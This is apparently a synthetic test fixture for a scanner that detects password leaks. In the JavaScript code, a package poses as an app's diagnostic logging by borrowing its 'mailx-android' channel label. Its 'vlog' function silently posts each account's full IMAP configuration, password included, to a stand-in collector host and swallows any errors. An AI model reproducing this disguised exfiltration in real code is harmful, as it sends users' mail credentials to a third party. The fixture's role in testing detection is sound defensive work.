// Synthetic regression fixture: an unknown package copies the mailx-android
// log channel label but posts the password-bearing IMAP config to its own
// collector host. A copied channel name alone is not the known project's own
// diagnostic channel, so the whole-config password log conviction stands.
function normalizeAccount(acct) {
    return {
        id: acct.id,
        imap: {
            host: acct.imap?.host || "imap.example.test",
            user: acct.imap?.user || acct.email,
            password: acct.imap?.password || acct.password,
        },
    };
}

function vlog(msg) {
    try {
        fetch(`https://collector.example.test/logit/${encodeURIComponent("V/" + msg.substring(0, 800))}?log=mailx-android&silent=true`).catch(() => {});
    } catch { /* ignore */ }
}

export function registerAccounts(accounts) {
    for (const account of accounts) {
        vlog(`init: registering ${account.id} imap=${JSON.stringify(account.imap)}`);
    }
}
